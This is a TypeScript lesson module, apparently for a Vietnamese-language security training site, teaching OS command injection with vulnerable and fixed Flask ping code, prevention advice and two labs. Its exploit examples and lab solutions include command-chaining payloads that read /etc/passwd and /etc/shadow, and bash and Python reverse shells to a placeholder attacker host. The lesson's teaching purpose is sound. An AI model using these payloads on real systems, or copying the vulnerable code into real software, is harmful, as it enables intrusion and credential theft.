import { VulnModule } from "../vulnerabilities";

export const cmdi: VulnModule = {
  id: "cmdi",
  title: "Command Injection (OS Injection)",
  icon: "Terminal",
  category: "Injection",
  severity: "Critical",
  owaspRef: "A03:2021 - Injection",
  description:
    "Command Injection xảy ra khi ứng dụng truyền dữ liệu không an toàn vào system shell. Attacker có thể thực thi lệnh hệ thống tùy ý trên server.",
  howItWorks: `Khi ứng dụng sử dụng các hàm như os.system(), subprocess.call() với shell=True, hoặc tương tự, và truyền user input trực tiếp vào command string:

os.system(f"ping -c 4 {user_input}")

Nếu user_input = "8.8.8.8; cat /etc/passwd"
Command thực thi: ping -c 4 8.8.8.8; cat /etc/passwd

Dấu ; phân tách 2 lệnh → cả ping VÀ cat đều được thực thi.`,
  impact: [
    "Thực thi bất kỳ lệnh nào trên server",
    "Đọc/ghi/xóa file hệ thống",
    "Tạo reverse shell → full control",
    "Pivot vào mạng nội bộ",
    "Cài đặt backdoor, malware",
  ],
  prevention: [
    "KHÔNG BAO GIỜ truyền user input vào system commands",
    "Sử dụng subprocess với shell=False và list arguments",
    "Whitelist validation cho input",
    "Sử dụng built-in libraries thay vì system commands",
    "Sandboxing và containerization",
  ],
  examples: [
    {
      title: "Network Ping Utility",
      vulnerableCode: `import os

@app.route('/ping', methods=['POST'])
def ping():
    host = request.form['host']
    # ❌ VULNERABLE: Direct command injection
    output = os.popen(f'ping -c 4 {host}').read()
    return f'<pre>{output}</pre>'`,
      secureCode: `import subprocess
import re

@app.route('/ping', methods=['POST'])
def ping():
    host = request.form['host']
    
    # ✅ Whitelist validation
    if not re.match(r'^[a-zA-Z0-9.\\-]+$', host):
        return 'Invalid hostname', 400
    
    # ✅ subprocess with shell=False
    try:
        result = subprocess.run(
            ['ping', '-c', '4', host],
            capture_output=True, text=True, timeout=10
        )
        return f'<pre>{result.stdout}</pre>'
    except subprocess.TimeoutExpired:
        return 'Ping timeout', 408`,
      explanation:
        "subprocess.run() với list arguments và shell=False ngăn shell injection. Regex validation đảm bảo chỉ hostname hợp lệ.",
      exploitExample: `# Command chaining
8.8.8.8; cat /etc/passwd
8.8.8.8; whoami
8.8.8.8 && id

# Reverse shell
8.8.8.8; bash -i >& /dev/tcp/attacker_ip/4444 0>&1
8.8.8.8; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("attacker_ip",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Using pipes
8.8.8.8 | cat /etc/shadow
8.8.8.8 | ls -la /

# Backticks
8.8.8.8 \`whoami\`

# $() syntax
8.8.8.8 $(cat /etc/passwd)`,
    },
  ],
  relatedTools: ["Burp Suite", "Commix", "Netcat", "Metasploit"],
  labs: [
    {
      id: "cmdi-lab-1",
      title: "CMDi Lab 1: Basic Command Injection",
      difficulty: "Beginner",
      category: "Command Injection",
      description: "Khai thác form ping đơn giản để thực thi lệnh OS.",
      objective: "Đọc nội dung file /etc/passwd thông qua ping form.",
      hints: [
        "Thử thêm dấu ; sau IP address",
        "Thử các command separator: ;, &&, ||, |",
        "Sau dấu separator, thêm lệnh Linux bất kỳ",
      ],
      solution: `Input: 127.0.0.1; cat /etc/passwd

Các variant:
127.0.0.1 && cat /etc/passwd
127.0.0.1 | cat /etc/passwd
127.0.0.1 || cat /etc/passwd`,
      tools: ["Browser", "Burp Suite"],
      steps: [
        "Ping bình thường: 127.0.0.1",
        "Thử injection: 127.0.0.1; id",
        "Nếu thành công: 127.0.0.1; cat /etc/passwd",
        "Thử reverse shell",
      ],
    },
    {
      id: "cmdi-lab-2",
      title: "CMDi Lab 2: Reverse Shell via Command Injection",
      difficulty: "Advanced",
      category: "Command Injection",
      description: "Sử dụng command injection để lấy reverse shell access.",
      objective:
        "Thiết lập reverse shell từ target server về attacker machine.",
      hints: [
        "Set up netcat listener trên attacker machine trước",
        "Sử dụng bash reverse shell one-liner",
        "Nếu bash bị chặn, thử python hoặc nc",
      ],
      solution: `# Trên attacker:
nc -lvnp 4444

# Payload trong ping form:
127.0.0.1; bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1

# Alternative nếu bash bị chặn:
127.0.0.1; python3 -c 'import os,socket,subprocess;s=socket.socket();s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`,
      tools: ["Netcat", "Burp Suite", "Metasploit"],
      steps: [
        "Start nc listener: nc -lvnp 4444",
        "Xác nhận command injection hoạt động",
        "Inject reverse shell payload",
        "Nhận shell trên listener",
        "Upgrade shell: python3 -c \"import pty;pty.spawn('/bin/bash')\"",
      ],
    },
  ],
  references: [
    {
      title: "OWASP Command Injection",
      url: "https://owasp.org/www-community/attacks/Command_Injection",
    },
    {
      title: "PayloadsAllTheThings - Command Injection",
      url: "https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection",
    },
  ],
};
